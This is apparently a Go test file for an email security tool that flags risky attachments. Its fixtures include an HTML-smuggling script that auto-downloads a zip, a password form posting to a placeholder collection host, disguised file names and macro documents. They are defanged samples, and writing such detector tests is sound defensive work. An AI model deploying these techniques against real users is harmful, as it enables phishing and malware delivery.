package deepfake

import (
	"archive/tar"
	"archive/zip"
	"bytes"
	"compress/gzip"
	"encoding/binary"
	"fmt"
	"slices"
	"strings"
	"testing"

	"github.com/1sec-project/1sec/internal/core"
)

func zipOf(t testing.TB, files ...string) []byte {
	t.Helper()
	var b bytes.Buffer
	w := zip.NewWriter(&b)
	for i := 0; i+1 < len(files); i += 2 {
		f, err := w.Create(files[i])
		if err != nil {
			t.Fatal(err)
		}
		_, _ = f.Write([]byte(files[i+1]))
	}
	if w.Close() != nil {
		t.Fatal("zip")
	}
	return b.Bytes()
}

// locked sets the bit that says a file needs a password.
func lockZip(data []byte) []byte {
	data = bytes.Clone(data)
	for at := 0; ; {
		i := bytes.Index(data[at:], []byte("PK\x01\x02"))
		if i < 0 {
			return data
		}
		at += i
		data[at+8] |= 1
		at += 4
	}
}

func gz(name string, data []byte) []byte {
	var b bytes.Buffer
	w := gzip.NewWriter(&b)
	w.Name = name
	_, _ = w.Write(data)
	_ = w.Close()
	return b.Bytes()
}

func tarOf(files ...string) []byte {
	var b bytes.Buffer
	w := tar.NewWriter(&b)
	for _, name := range files {
		_ = w.WriteHeader(&tar.Header{Name: name, Mode: 0o644, Size: 1})
		_, _ = w.Write([]byte("x"))
	}
	_ = w.Close()
	return b.Bytes()
}

// fakeProgram has the first bytes of a Windows program and no code.
func fakeProgram() string {
	p := make([]byte, 96)
	copy(p, "MZ")
	binary.LittleEndian.PutUint32(p[60:], 64)
	copy(p[64:], "PE\x00\x00")
	return string(p)
}

func utf16le(text string) string { return "\xFF\xFE" + string(wide(text)) }

const (
	officeTypes = `<Types><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>`
	macroTypes  = `<Types><Override PartName="/word/x.bin" ContentType="application/vnd.ms-office.vbaProject"/></Types>`
	smuggler    = `<html><body><script>var a=atob("UEsDBA==");var b=new Blob([a]);var l=document.createElement("a");l.href=URL.createObjectURL(b);l.download="invoice.zip";l.click();</script></body></html>`
	signIn      = `<html><body><form action="https://collect.example/p"><input name=u><input type="password" name=p></form></body></html>`
	templateRel = `<Relationships><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="%s" TargetMode="External"/></Relationships>`
)

func TestLookIntoFiles(t *testing.T) {
	many := []string{}
	for i := range 20 {
		many = append(many, fmt.Sprintf("src/%d.js", i), "x", fmt.Sprintf("src/%d.html", i), signIn)
	}
	for name, tc := range map[string]struct {
		file string
		data string
		want []string
	}{
		"program":                {"setup.exe", fakeProgram(), []string{fileProgram}},
		"program as a document":  {"invoice.pdf", fakeProgram(), []string{fileDisguised}},
		"double ending":          {"invoice.pdf.exe", "x", []string{fileDisguised}},
		"many spaces":            {"invoice.pdf            .scr", "x", []string{fileDisguised}},
		"turned around":          {"invoice\u202efdp.exe", "x", []string{fileDisguised}},
		"dot at the end":         {"run.vbs. ", "x", []string{fileProgram}},
		"shortcut by content":    {"open", string(lnkStart), []string{fileProgram}},
		"disk image":             {"scan.iso", "x", []string{fileProgram}},
		"script":                 {"invoice.js", "x", []string{fileScript}},
		"bad shortcut":           {"a.url", "[InternetShortcut]\r\nURL=file://files.example/a.exe", []string{fileProgram}},
		"in an archive":          {"a.zip", string(zipOf(t, "invoice/invoice.exe", "x")), []string{fileProgram}},
		"disguised in archive":   {"a.zip", string(zipOf(t, "invoice.pdf.lnk", "x")), []string{fileDisguised}},
		"content in archive":     {"a.zip", string(zipOf(t, "invoice.pdf", fakeProgram())), []string{fileDisguised}},
		"archive in archive":     {"a.zip", string(zipOf(t, "b.zip", string(zipOf(t, "b.hta", "x")))), []string{fileProgram}},
		"too deep":               {"a.zip", string(zipOf(t, "b.zip", string(zipOf(t, "c.zip", string(zipOf(t, "b.hta", "x")))))), []string{fileUnknown}},
		"archive without ending": {"a.dat", string(zipOf(t, "x.cmd", "x")), []string{fileProgram}},
		"locked":                 {"a.zip", string(lockZip(zipOf(t, "a.txt", "x"))), []string{fileLocked}},
		"locked program":         {"a.zip", string(lockZip(zipOf(t, "a.exe", "x"))), []string{fileLocked, fileProgram}},
		"gzip":                   {"po.gz", string(gz("po.exe", []byte(fakeProgram()))), []string{fileProgram}},
		"gzip without a name":    {"po.pdf.gz", string(gz("", []byte(fakeProgram()))), []string{fileDisguised}},
		"tar":                    {"po.tgz", string(gz("", tarOf("a.txt", "po.scr"))), []string{fileProgram}},
		"damaged":                {"a.zip", "PK\x03\x04 broken", []string{fileUnknown}},
		"another archive":        {"a.rar", "Rar!", []string{fileUnknown}},
		"macros":                 {"a.docm", string(zipOf(t, "[Content_Types].xml", officeTypes, "word/vbaProject.bin", "x")), []string{fileMacros}},
		"macros, renamed":        {"a.docm", string(zipOf(t, "[Content_Types].xml", macroTypes, "word/x.bin", "x")), []string{fileMacros}},
		"macros, old format":     {"a.xls", string(oleStart) + string(wide("_VBA_PROJECT")), []string{fileMacros}},
		"macros in archive":      {"a.zip", string(zipOf(t, "a.docm", string(zipOf(t, "[Content_Types].xml", officeTypes, "word/vbaProject.bin", "x")))), []string{fileMacros}},
		"outside template":       {"a.docx", string(zipOf(t, "[Content_Types].xml", officeTypes, "word/_rels/settings.xml.rels", fmt.Sprintf(templateRel, "https://files.example/t.dotm"))), []string{fileTemplate}},
		"outside template, rtf":  {"a.rtf", `{\rtf1{\*\template http://files.example/t}}`, []string{fileTemplate}},
		"locked document":        {"a.docx", string(oleStart) + string(wide("EncryptedPackage")), []string{fileLocked}},
		"page builds a file":     {"invoice.html", smuggler, []string{fileBuilds}},
		"the same in UTF-16":     {"invoice.html", utf16le(smuggler), []string{fileBuilds}},
		"the same, no name":      {"voice", smuggler, []string{fileBuilds}},
		"behind a long text":     {"invoice.html", strings.Repeat(" ", 3<<20) + smuggler, []string{fileBuilds}},
		"the same in an archive": {"a.zip", string(zipOf(t, "a.html", smuggler)), []string{fileBuilds}},
		"page with a password":   {"login.htm", signIn, []string{filePassword}},
		"page hides code":        {"a.html", `<script>document.write(unescape("%3Cscript%3E"))</script>`, []string{fileHidden}},
		"page moves on":          {"voice.html", `<script>window.location.href = "https://collect.example/x"</script>`, []string{fileForwards}},
		"page moves on, meta":    {"voice.html", `<meta http-equiv="refresh" content="0; url=https://collect.example/x">`, []string{fileForwards}},
		"drawing with code":      {"a.svg", `<svg xmlns="http://www.w3.org/2000/svg"><script>location="https://x.example"</script></svg>`, []string{fileDrawing}},

		"document":            {"report.pdf", "%PDF-1.7", nil},
		"text with MZ":        {"mz.txt", "MZ is the abbreviation of a place. " + strings.Repeat("x", 100) + "", nil},
		"website as a name":   {"example.com", "x", nil},
		"version in the name": {"report.v1.2.docx", string(zipOf(t, "[Content_Types].xml", officeTypes, "word/document.xml", "x")), nil},
		"own template":        {"a.docx", string(zipOf(t, "[Content_Types].xml", officeTypes, "word/_rels/settings.xml.rels", fmt.Sprintf(templateRel, "file:///C:/Users/li/Templates/letter.dotx"))), nil},
		"pictures":            {"photos.zip", string(zipOf(t, "a.jpg", "x", "b.jpg", "x")), nil},
		"a saved web site":    {"site.zip", string(zipOf(t, many...)), nil},
		"plain page":          {"a.html", "<html><body><a href=https://shop.example>Shop</a></body></html>", nil},
		"ordinary drawing":    {"logo.svg", `<svg xmlns="http://www.w3.org/2000/svg"><path d="M0 0"/></svg>`, nil},
		"invitation":          {"invite.ics", "BEGIN:VCALENDAR", nil},
		"signature":           {"smime.p7s", "x", nil},
		"patch":               {"fix.patch", "--- a/run.bat\n+++ b/run.bat", nil},
		"shortcut to a page":  {"a.url", "[InternetShortcut]\r\nURL=https://shop.example", nil},
		"logs":                {"log.gz", string(gz("log.txt", []byte("line"))), nil},
		"spreadsheet":         {"a.xls", string(oleStart) + string(wide("Workbook")), nil},
	} {
		var f FileInspector
		got, complete := f.Look(tc.file, "", []byte(tc.data))
		var found []string
		for _, what := range got {
			found = append(found, what.(string))
		}
		slices.Sort(found)
		slices.Sort(tc.want)
		if !slices.Equal(found, tc.want) || complete == (slices.Contains(tc.want, fileUnknown) || slices.Contains(tc.want, fileLocked)) {
			t.Errorf("%s: %v, want %v (complete %v)", name, found, tc.want, complete)
		}
	}
	product := append(many, "bin/tool.exe", fakeProgram())
	if got, _ := new(FileInspector).Look("product.zip", "", zipOf(t, product...)); len(got) != 1 || got[0] != fileDeep {
		t.Errorf("product: %v", got)
	}
}

func TestBombsStayBounded(t *testing.T) {
	bomb := zipOf(t, "a.html", strings.Repeat(" ", maxUnpackFile))
	var f FileInspector
	for range 10 {
		f.Look("a.zip", "", bomb)
	}
	if f.used > maxUnpacked {
		t.Fatalf("%d bytes were unpacked", f.used)
	}
	if got, complete := f.Look("a.zip", "", bomb); complete || len(got) != 1 || got[0] != fileUnknown {
		t.Errorf("an unread file was not named: %v", got)
	}
	if got, _ := new(FileInspector).Look("a.zip", "", bytes.Repeat([]byte("PK\x01\x02"), maxZipEntries+1)); len(got) != 1 || got[0] != fileUnknown {
		t.Errorf("%v", got)
	}
}

func TestFilesOfMessages(t *testing.T) {
	with := func(e *core.SecurityEvent, name string, findings ...any) *core.SecurityEvent {
		e.Details["attachments"] = []any{name}
		e.Details["attachment_details"] = []any{map[string]any{"name": name, "findings": findings}}
		return e
	}
	text := "Please find the file attached."
	stranger := func() *core.SecurityEvent { return letter("Li Wei <li@web.example>", "", "File", text) }
	proven := func() *core.SecurityEvent {
		return letter("Li Wei <li@partner.example>", passes("partner.example"), "File", text)
	}
	office := func() *core.SecurityEvent {
		return letter("Tom <tom@harborline.example>", passes("harborline.example"), "File", text)
	}
	forged := func() *core.SecurityEvent {
		return letter("Li Wei <li@web.example>", "spf=fail; dmarc=fail header.from=web.example", "File", text)
	}
	password := letter("Li Wei <li@web.example>", "", "File", "The password: 4711")
	enable := letter("Li Wei <li@web.example>", "", "File", "Please click on Enable Content to see it.")
	for name, tc := range map[string]struct {
		mail *core.SecurityEvent
		kind string
		want core.Severity
	}{
		"disguised":                {with(stranger(), "a.pdf", fileDisguised), "disguised_attachment", core.SeverityHigh},
		"disguised, from office":   {with(office(), "a.pdf", fileDisguised), "disguised_attachment", core.SeverityHigh},
		"double ending, one alert": {with(stranger(), "a.pdf.exe", fileDisguised), "disguised_attachment", core.SeverityHigh},
		"locked with password":     {with(password, "a.zip", fileLocked, fileProgram), "disguised_attachment", core.SeverityHigh},
		"program":                  {with(stranger(), "a.exe", fileProgram), "risky_attachment", core.SeverityMedium},
		"program, forged":          {with(forged(), "a.exe", fileProgram), "risky_attachment", core.SeverityHigh},
		"program, from office":     {with(office(), "a.exe", fileProgram), "risky_attachment", core.SeverityLow},
		"program, first contact":   {with(proven(), "a.exe", fileProgram), "risky_attachment", core.SeverityMedium},
		"macros":                   {with(stranger(), "a.docm", fileMacros), "risky_attachment", core.SeverityMedium},
		"macros, asks to enable":   {with(enable, "a.docm", fileMacros), "risky_attachment", core.SeverityHigh},
		"macros, from office":      {with(office(), "a.docm", fileMacros), "risky_attachment", core.SeverityLow},
		"sign-in page":             {with(stranger(), "a.html", filePassword), "risky_attachment", core.SeverityMedium},
		"drawing":                  {with(stranger(), "a.svg", fileDrawing), "svg_attachment", core.SeverityMedium},
		"product":                  {with(stranger(), "a.zip", fileDeep), "risky_attachment", core.SeverityLow},
		"locked only":              {with(stranger(), "a.zip", fileLocked), "", 0},
		"not looked into":          {with(stranger(), "a.rar", fileUnknown), "", 0},
		"junk":                     {with(stranger(), "a.rar", 7, "other"), "", 0},
	} {
		got, n := judgedWith(t, nil, tc.mail)
		files := map[string]core.Severity{}
		for kind, severity := range got {
			if strings.HasSuffix(kind, "_attachment") {
				files[kind] = severity
			}
		}
		if tc.kind == "" && len(files) != 0 || tc.kind != "" && (len(files) != 1 || files[tc.kind] != tc.want) {
			t.Errorf("%s: %v (%d alerts)", name, got, n)
		}
	}

	// A partner who wrote before sends macros every month.
	monthly := []*core.SecurityEvent{with(proven(), "a.xlsm", fileMacros)}
	if a := only(days(t, nil, monthly, monthly), "risky_attachment"); a == nil || a.Severity != core.SeverityLow {
		t.Errorf("known partner: %+v", a)
	}
}

func FuzzLookIntoFiles(f *testing.F) {
	f.Add("a.zip", zipOf(f, "b.zip", string(zipOf(f, "b.hta", "x"))))
	f.Add("a.tgz", gz("", tarOf("a.exe")))
	f.Add("a.docx", zipOf(f, "[Content_Types].xml", macroTypes))
	f.Add("a.html", []byte(smuggler))
	f.Fuzz(func(t *testing.T, name string, data []byte) {
		var in FileInspector
		in.Look(name, "", data)
		if in.used > maxUnpacked {
			t.Fatal(in.used)
		}
	})
}
